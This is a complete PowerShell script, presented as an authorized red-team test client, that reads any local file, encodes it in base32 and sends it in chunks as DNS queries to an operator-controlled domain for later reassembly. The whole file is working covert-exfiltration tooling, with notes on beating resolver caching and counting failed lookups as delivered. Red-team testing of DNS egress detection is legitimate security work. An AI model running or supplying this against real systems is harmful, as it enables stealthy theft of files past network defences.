<#
.SYNOPSIS
    DNS exfiltration test client - authorized lab / red-team use only.

.DESCRIPTION
    Splits a local file into DNS-safe base32 chunks and sends each chunk as
    the left-most labels of DNS queries against a zone you control:

        Data query   : <seq>.<total>.<base32chunk>.<session>.<Domain>
        Start marker : start.<nameB32>.<size>.<sha8>.<session>.<Domain>
        End marker   : end.<sha8>.<session>.<Domain>

    Your authoritative DNS server only needs to LOG the query names it
    receives; reassembly happens offline (see reassemble.py alongside this
    script).

    Design notes:
      - Queries are A-record lookups. NXDOMAIN / timeout / SERVFAIL are
        expected and are NOT failures - the query still reaches the
        authoritative server, which is what matters for exfil testing.
      - Every query name is unique, so resolver caching cannot drop chunks.
      - Base32 (RFC 4648, unpadded) uses only A-Z and 2-7: DNS-safe and
        case-insensitive (some resolvers lowercase everything).
      - Respects DNS limits: max 63 chars per label, max 253 chars per name.
        The chunk size is auto-shrunk to fit your domain length.

.PARAMETER FilePath
    Path of the file to transmit.

.PARAMETER Domain
    The delegated test zone that resolves to your DNS server,
    e.g. 'ex.lab.example.com'.

.PARAMETER DnsServer
    Optional. Query this resolver / authoritative server directly instead of
    using the system resolver (bypasses local caching for cleaner tests).

.PARAMETER ChunkBytes
    Raw bytes per query (default 30 -> 48 base32 chars). Hard-capped at 39
    (63-char label limit) and auto-reduced if the name would exceed 253 chars.

.PARAMETER DelayMs
    Pause between queries in milliseconds (default 100; 0 = no delay).

.PARAMETER Method
    'Resolve' = Resolve-DnsName (Windows 8.1+ / Server 2012 R2+).
    'DotNet'  = [System.Net.Dns] (works on any Windows PowerShell 5.1 host).

.EXAMPLE
    .\Invoke-DnsExfilTest.ps1 -FilePath .\sample.txt -Domain ex.lab.example.com

.EXAMPLE
    .\Invoke-DnsExfilTest.ps1 -FilePath C:\temp\report.pdf -Domain ex.lab.example.com -DnsServer 203.0.113.10 -DelayMs 20
#>

#requires -Version 5.1

[CmdletBinding()]
param(
    [Parameter(Mandatory = $true)]
    [ValidateScript({ Test-Path -LiteralPath $_ -PathType Leaf })]
    [string]$FilePath,

    [Parameter(Mandatory = $true)]
    [ValidatePattern('^[A-Za-z0-9]([A-Za-z0-9-]{0,61}[A-Za-z0-9])?(\.[A-Za-z0-9]([A-Za-z0-9-]{0,61}[A-Za-z0-9])?)+$')]
    [string]$Domain,

    [string]$DnsServer = '',

    [ValidateRange(1, 39)]
    [int]$ChunkBytes = 30,

    [ValidateRange(0, 60000)]
    [int]$DelayMs = 100,

    [ValidateSet('Resolve', 'DotNet')]
    [string]$Method = 'Resolve'
)

# ---------------------------------------------------------------------------
# Base32 encoding (RFC 4648, unpadded)
# ---------------------------------------------------------------------------
function ConvertTo-Base32 {
    param([Parameter(Mandatory = $true)][byte[]]$Bytes)

    $alphabet = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567'
    $sb       = [System.Text.StringBuilder]::new()
    $buf      = 0      # bit accumulator - never holds more than 12 bits
    $bits     = 0

    foreach ($b in $Bytes) {
        $buf   = (($buf -shl 8) -bor $b) -band 0xFFF
        $bits += 8
        while ($bits -ge 5) {
            $bits -= 5
            [void]$sb.Append($alphabet[($buf -shr $bits) -band 31])
            $buf   = $buf -band ((1 -shl $bits) - 1)
        }
    }
    if ($bits -gt 0) {
        [void]$sb.Append($alphabet[($buf -shl (5 - $bits)) -band 31])
    }
    $sb.ToString()
}

# ---------------------------------------------------------------------------
# Query transport - NXDOMAIN/timeout counts as delivered (see notes above)
# ---------------------------------------------------------------------------
$script:UseResolve = $false
if ($Method -eq 'Resolve') {
    $script:UseResolve = [bool](Get-Command -Name Resolve-DnsName -ErrorAction SilentlyContinue)
    if (-not $script:UseResolve) {
        Write-Warning 'Resolve-DnsName not available - falling back to [System.Net.Dns].'
    }
}

$script:Answered = 0
$script:NoAnswer = 0

function Send-DnsQuery {
    param([Parameter(Mandatory)][string]$Name)

    if ($script:UseResolve) {
        try {
            if ($DnsServer) {
                Resolve-DnsName -Name $Name -Type A -Server $DnsServer -NoHostsFile -ErrorAction Stop | Out-Null
            } else {
                Resolve-DnsName -Name $Name -Type A -NoHostsFile -ErrorAction Stop | Out-Null
            }
            $script:Answered++
        } catch {
            $script:NoAnswer++
        }
    } else {
        try {
            [void][System.Net.Dns]::GetHostEntry($Name)
            $script:Answered++
        } catch {
            $script:NoAnswer++
        }
    }
}

# ---------------------------------------------------------------------------
# Prepare payload
# ---------------------------------------------------------------------------
$FullPath   = (Resolve-Path -LiteralPath $FilePath).Path
$RawBytes   = [System.IO.File]::ReadAllBytes($FullPath)
$FileLength = $RawBytes.Length
$FileName   = [System.IO.Path]::GetFileName($FullPath)

if ($FileLength -eq 0) { throw "File is empty: $FullPath" }

$Sha256 = [System.Security.Cryptography.SHA256]::Create()
try {
    $HashHex = [BitConverter]::ToString($Sha256.ComputeHash($RawBytes)).Replace('-', '').ToLowerInvariant()
} finally { $Sha256.Dispose() }
$Sha8 = $HashHex.Substring(0, 8)

$Session = [guid]::NewGuid().ToString('N').Substring(0, 8).ToUpperInvariant()

# Auto-shrink chunk size so the full query name stays <= 253 chars.
# Layout: seq(5) . total(5) . data . session(8) . Domain
$Overhead     = 5 + 1 + 5 + 1 + 8 + 1 + $Domain.Length
$MaxDataChars = 253 - $Overhead
if ($MaxDataChars -lt 16) { throw "Domain too long for a usable chunk size: $Domain" }
$MaxChunk = [int][math]::Floor($MaxDataChars * 5 / 8)
if ($MaxChunk -gt 39) { $MaxChunk = 39 }                # 63-char label limit
if ($ChunkBytes -gt $MaxChunk) {
    Write-Warning ("ChunkBytes reduced from {0} to {1} to stay within DNS name limits." -f $ChunkBytes, $MaxChunk)
    $ChunkBytes = $MaxChunk
}
if ($ChunkBytes -lt 5) { throw "Effective chunk size is only $ChunkBytes bytes - use a shorter -Domain." }

$TotalChunks = [int][math]::Ceiling($FileLength / $ChunkBytes)

$NameB32 = ConvertTo-Base32 ([System.Text.Encoding]::ASCII.GetBytes($FileName))
if ($NameB32.Length -gt 48) { $NameB32 = $NameB32.Substring(0, 48) }   # truncate very long names

# ---------------------------------------------------------------------------
# Transmit
# ---------------------------------------------------------------------------
$Stopwatch = [System.Diagnostics.Stopwatch]::StartNew()

Write-Host 'DNS exfil test'
Write-Host "  file    : $FullPath ($FileLength bytes)"
Write-Host "  sha256  : $HashHex"
Write-Host "  session : $Session"
Write-Host "  domain  : $Domain"
Write-Host "  chunking: $ChunkBytes bytes/query -> $TotalChunks data queries, ${DelayMs}ms delay"
Write-Host ''

# Start marker: start.<nameB32>.<size>.<sha8>.<session>.<Domain>
Send-DnsQuery -Name ('start.{0}.{1}.{2}.{3}.{4}' -f $NameB32, $FileLength, $Sha8, $Session, $Domain)
if ($DelayMs -gt 0) { Start-Sleep -Milliseconds $DelayMs }

for ($i = 0; $i -lt $TotalChunks; $i++) {
    $Offset = $i * $ChunkBytes
    $Take   = [int][math]::Min($ChunkBytes, $FileLength - $Offset)

    $Chunk   = New-Object byte[] $Take
    [Array]::Copy($RawBytes, $Offset, $Chunk, 0, $Take)

    $DataB32 = ConvertTo-Base32 -Bytes $Chunk
    $QName   = '{0:d5}.{1:d5}.{2}.{3}.{4}' -f $i, ($TotalChunks - 1), $DataB32, $Session, $Domain

    if ($QName.Length -gt 253) { throw "Internal error: query name exceeded 253 chars: $QName" }
    Send-DnsQuery -Name $QName
    if ($DelayMs -gt 0) { Start-Sleep -Milliseconds $DelayMs }

    if (($i % 10) -eq 0 -or $i -eq ($TotalChunks - 1)) {
        $pct = [int]((($i + 1) / $TotalChunks) * 100)
        Write-Progress -Id 1 -Activity "DNS exfil test ($Session)" -Status ('chunk {0} / {1}' -f ($i + 1), $TotalChunks) -PercentComplete $pct
    }
}
Write-Progress -Id 1 -Activity "DNS exfil test ($Session)" -Completed

# End marker: end.<sha8>.<session>.<Domain>
Send-DnsQuery -Name ('end.{0}.{1}.{2}' -f $Sha8, $Session, $Domain)

# ---------------------------------------------------------------------------
# Summary
# ---------------------------------------------------------------------------
$Elapsed = $Stopwatch.Elapsed.TotalSeconds
$Rate    = if ($Elapsed -gt 0) { [int]($FileLength / $Elapsed) } else { 0 }

Write-Host ''
Write-Host 'Done.'
Write-Host ("  session      : {0}" -f $Session)
Write-Host ("  queries sent : {0} data + 2 (start/end)" -f $TotalChunks)
Write-Host ("  answered     : {0}" -f $script:Answered)
Write-Host ("  no-answer*   : {0}" -f $script:NoAnswer)
Write-Host ("  elapsed      : {0:N1}s  (~{1} bytes/s)" -f $Elapsed, $Rate)
Write-Host ("  sha256       : {0}  <- verify this after reassembly" -f $HashHex)
Write-Host ''
Write-Host '* no-answer = NXDOMAIN/timeout: expected if your zone answers NXDOMAIN.'
Write-Host '  The query still reaches your authoritative server and is logged there.'
Write-Host 'Reassemble with reassemble.py, then compare the SHA-256 above.'
